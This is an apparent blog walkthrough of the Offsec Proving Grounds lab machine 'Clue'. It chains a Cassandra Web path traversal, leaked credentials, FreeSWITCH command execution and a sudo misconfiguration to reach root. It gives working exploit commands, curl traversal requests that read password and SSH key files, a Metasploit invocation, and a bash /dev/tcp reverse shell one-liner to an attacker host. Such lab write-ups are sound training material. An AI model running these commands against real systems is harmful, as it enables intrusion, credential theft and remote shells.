---
layout: post
title: "Offsec Proving Grounds - Clue Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-29
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux]
img: ":2025-11-29-clue/Pasted-image-20251129115348.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Clue — Proving Grounds

**IP:** 192.168.182.240  
**OS:** Linux (Debian)  
**Stack:** Cassandra Web 0.5.0, FreeSWITCH 1.10.x, Samba, Apache  
**Vulnerability chain:** Cassandra Web path traversal → process cmdline cred leak → FreeSWITCH auth RCE → freeswitch shell → su cassie → sudo cassandra-web path traversal → anthony SSH key → root

---

## Overview

Clue is a box where every service feeds into the next one. A path traversal vulnerability in Cassandra Web lets you read arbitrary files — including the live process command line, which leaks the application's own credentials. Those credentials unlock FreeSWITCH, and a sudo misconfiguration lets you spin up another instance of the same vulnerable application as root, reading SSH keys that were never meant to be accessible. The theme here is knowing what to read once you have a file-read primitive.

---

## Reconnaissance

### 2.1 Port Scan

```bash
export ip=192.168.182.240
nmap -Pn -p- -O -sV -sS -sC -A $ip
```

**Open ports:**

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 7.9p1 Debian |
| 80/tcp | HTTP | Apache 2.4.38 (403 Forbidden) |
| 139/445/tcp | SMB | Samba 4.9.5-Debian |
| 3000/tcp | HTTP | Thin httpd (Cassandra Web) |
| 8021/tcp | FreeSWITCH | mod_event_socket |

```
PORT     STATE SERVICE          VERSION
22/tcp   open  ssh              OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp   open  http             Apache httpd 2.4.38
139/tcp  open  netbios-ssn      Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn      Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
3000/tcp open  http             Thin httpd — Cassandra Web
8021/tcp open  freeswitch-event FreeSWITCH mod_event_socket
```

### 2.2 Service / Web Enumeration

**Port 80:** Returned a 403 Forbidden. Nikto confirmed nothing actionable — outdated Apache version, no CGI directories, missing security headers only.

![:img](:2025-11-29-clue/Pasted-image-20251129115348.png)

**SMB (Port 445):** I enumerated shares with guest access.

```bash
smbclient -N -L //192.168.182.240
```

```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
backup          Disk      Backup web directory shares
IPC$            IPC       IPC Service (Samba 4.9.5-Debian)
```

![:img](:2025-11-29-clue/Pasted-image-20251129120632.png)

The `backup` share was accessible and contained `cassandra` and `freeswitch` directories matching the services on the scan. The `freeswitch/etc/` path mirrored the live filesystem — useful for identifying config file paths to target later via path traversal.

```bash
smbclient -N //192.168.182.240/backup
```

```
smb: \> ls freeswitch\*
  etc    D    0  Mon Aug  1 19:52:58 2022
  var    D    0  Mon Oct 25 00:26:29 2021
  usr    D    0  Mon Oct 25 00:26:29 2021
```

**Cassandra Web (Port 3000):** Navigating to port 3000 showed a Cassandra Web management interface (version 0.5.0).

![:img](:2025-11-29-clue/Pasted-image-20251129122803.png)

```bash
searchsploit cassandra web
```

![:img](:2025-11-29-clue/Pasted-image-20251129122800.png)

This returned **EDB 49362** — Cassandra Web 0.5.0 Remote File Read via path traversal. The vulnerability allows unauthenticated file reads by traversing directory boundaries in the URL.

**FreeSWITCH (Port 8021):** I probed port 8021 with netcat — the service prompted for authentication with `Content-Type: auth/request`. FreeSWITCH mod_event_socket requires a password to authenticate.

---

## Vulnerability Identification

Three attack surfaces identified:

1. **Cassandra Web 0.5.0 — Unauthenticated Path Traversal (EDB 49362)** — the URL path is not sanitised, allowing an attacker to traverse outside the application root and read arbitrary files. The `--path-as-is` curl flag is required to prevent client-side path normalisation.

2. **FreeSWITCH mod_event_socket — Authenticated Command Execution** — once authenticated with the event socket password, the FreeSWITCH `system` API command executes arbitrary OS commands in the context of the `freeswitch` service account.

3. **sudo cassandra-web** — cassie can run `cassandra-web` as root without a password. The same path traversal vulnerability in cassandra-web, running as root, allows reading files that are normally inaccessible — including other users' SSH private keys.

---

## Exploitation

### Step 1: Cassandra Web Path Traversal — Credential Extraction

I confirmed the path traversal by reading `/etc/passwd`:

```bash
python3 49362.py $ip /etc/passwd
```

![:img](:2025-11-29-clue/Pasted-image-20251129120804.png)

This revealed three user accounts: `cassie`, `anthony`, and `freeswitch`. I then read the running process command line to check for hardcoded credentials:

```bash
python3 49362.py $ip /proc/self/cmdline
```

![:img](:2025-11-29-clue/Pasted-image-20251129121012.png)

The binary output was the Cassandra Web process arguments — parsing them out:

```
/usr/bin/ruby2.5 /usr/local/bin/cassandra-web -u cassie -p SecondBiteTheApple330
```

**Credentials extracted:** `cassie:SecondBiteTheApple330`

I then used the same traversal to read the live FreeSWITCH event socket config, whose path I had identified from the SMB backup share:

```bash
curl http://$ip:3000/../../../../../../../../etc/freeswitch/autoload_configs/event_socket.conf.xml --path-as-is
```

![:img](:2025-11-29-clue/Pasted-image-20251129131026.png)

```xml
<param name="password" value="StrongClueConEight021"/>
```

I confirmed authentication to the event socket:

```bash
nc $ip 8021
auth StrongClueConEight021
# Reply-Text: +OK accepted
```

![:img](:2025-11-29-clue/Pasted-image-20251129131526.png)

### Step 2: FreeSWITCH Authenticated Command Execution → Shell

**Metasploit module:** `exploit/multi/misc/freeswitch_event_socket_cmd_exec`

FreeSWITCH's event socket exposes a `system` API that executes arbitrary OS commands. Authenticated access is sufficient to trigger it — the module uses the recovered password to authenticate and delivers a reverse shell.

```bash
msfconsole
use exploit/multi/misc/freeswitch_event_socket_cmd_exec
set RHOSTS 192.168.182.240
set LHOST <LHOST>
set LPORT 4444
set PASSWORD StrongClueConEight021
exploit
```

![:img](:2025-11-29-clue/Pasted-image-20251129131721.png)

![:img](:2025-11-29-clue/Pasted-image-20260613220656.png)

The module delivered a shell as `freeswitch`. I stabilised it:

```bash
script -qc /bin/bash /dev/null
```

![:img](:2025-11-29-clue/Pasted-image-20260613220709.png)

### Alternative — Manual Python Exploit (EDB 47799)

The original exploit hardcodes the default password `ClueCon`. I updated it to the recovered password:

```python
PASSWORD='StrongClueConEight021' # updated from event_socket.conf.xml
```

**Reference:** <https://www.exploit-db.com/exploits/47799>

```bash
python3 47799.py 192.168.182.240 'bash -i >& /dev/tcp/<LHOST>/4444 0>&1'
```

---

## Post-Exploitation / Local Enumeration

I ran linpeas for automated enumeration. It flagged cassie's `id_rsa` at `/home/cassie/id_rsa` in red:

![:img](:2025-11-29-clue/Pasted-image-20251129131618.png)

I also confirmed via the earlier path traversal that `sshd_config` only permitted `root` and `anthony` to login over SSH — cassie's key was not useful for SSH access. I switched to cassie using the credentials extracted earlier:

```bash
su - cassie
# Password: SecondBiteTheApple330
```

![:img](:2025-11-29-clue/Pasted-image-20260613220816.png)

I captured `local.txt` from cassie's home directory:

```
6acecfd40f74d05dcd5b0dad525675cd
```

![:img](:2025-11-29-clue/Pasted-image-20260613220819.png)

I then checked sudo permissions:

```bash
sudo -l
```

```
User cassie may run the following commands on clue:
    (ALL) NOPASSWD: /usr/local/bin/cassandra-web
```

![:img](:2025-11-29-clue/Pasted-image-20251129132003.png)

Cassie could run `cassandra-web` as root without a password — the same application with the path traversal vulnerability. I noted that `anthony` had a `.ssh` directory:

![:img](:2025-11-29-clue/Pasted-image-20251129144838.png)

---

## Privilege Escalation

### 6.1 Root — sudo cassandra-web Path Traversal → Anthony's SSH Key → Root

Port 3000 was already in use so I bound a new cassandra-web instance as root to port 444:

```bash
sudo cassandra-web -u cassie -p SecondBiteTheApple330 -B 444
```

![:img](:2025-11-29-clue/Pasted-image-20251129151811.png)

I read anthony's `.bash_history` first to understand the SSH key setup:

```bash
curl localhost:444/../../../../../../../../home/anthony/.bash_history --path-as-is
```

```
ssh-keygen
cp .ssh/id_rsa.pub .ssh/authorized_keys
sudo cp .ssh/id_rsa.pub /root/.ssh/authorized_keys
```

Anthony's public key had been copied to root's `authorized_keys`. I retrieved his private key and SSHed in as root:

```bash
curl localhost:444/../../../../../../../../home/anthony/.ssh/id_rsa --path-as-is -o id_rsa
chmod 600 id_rsa
ssh -i id_rsa -l root 127.0.0.1
```

![:img](:2025-11-29-clue/Pasted-image-20251129152047.png)

I received a shell as **root**.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
clue
root
39163ad7fe7bf6ad678d098c3110d9dc

inet 192.168.182.240/24
```

![:img](:2025-11-29-clue/Pasted-image-20260613220940.png)

![:img](:2025-11-29-clue/Pasted-image-20260613221234.png)

---

## What I Learned

**What worked:** Reading `/proc/self/cmdline` once the path traversal was confirmed. Applications that pass credentials as command-line arguments expose them to any process that can read `/proc` — and an unauthenticated file-read vulnerability on a web service is exactly that kind of oracle.

**What I got stuck on:** Knowing which FreeSWITCH config file to read. The SMB backup share listing the `freeswitch/etc/` directory structure was what made this possible — without that map of the filesystem, you'd need to guess config paths. Always enumerate SMB shares early.

**Key takeaway:** A file-read primitive is only as powerful as your knowledge of what to read. Build a map of the target's filesystem before you start traversing — service config paths, process cmdlines, and SSH directories are the high-value targets. The SMB backup share here was effectively a filesystem roadmap.

---

## References

- <https://www.exploit-db.com/exploits/49362> — Cassandra Web 0.5.0 Remote File Read
- <https://www.exploit-db.com/exploits/47799> — FreeSWITCH 1.10.1 Command Execution
- <https://developer.signalwire.com/freeswitch/FreeSWITCH-Explained/Modules/mod_event_socket_1048924/>
- <https://docs.astppbilling.org/itplmars/v5/how-to-change-freeswitch-event-socket-password-56435594.html>
- CWE-22: Path Traversal
- CWE-214: Invocation of Process Using Visible Sensitive Information
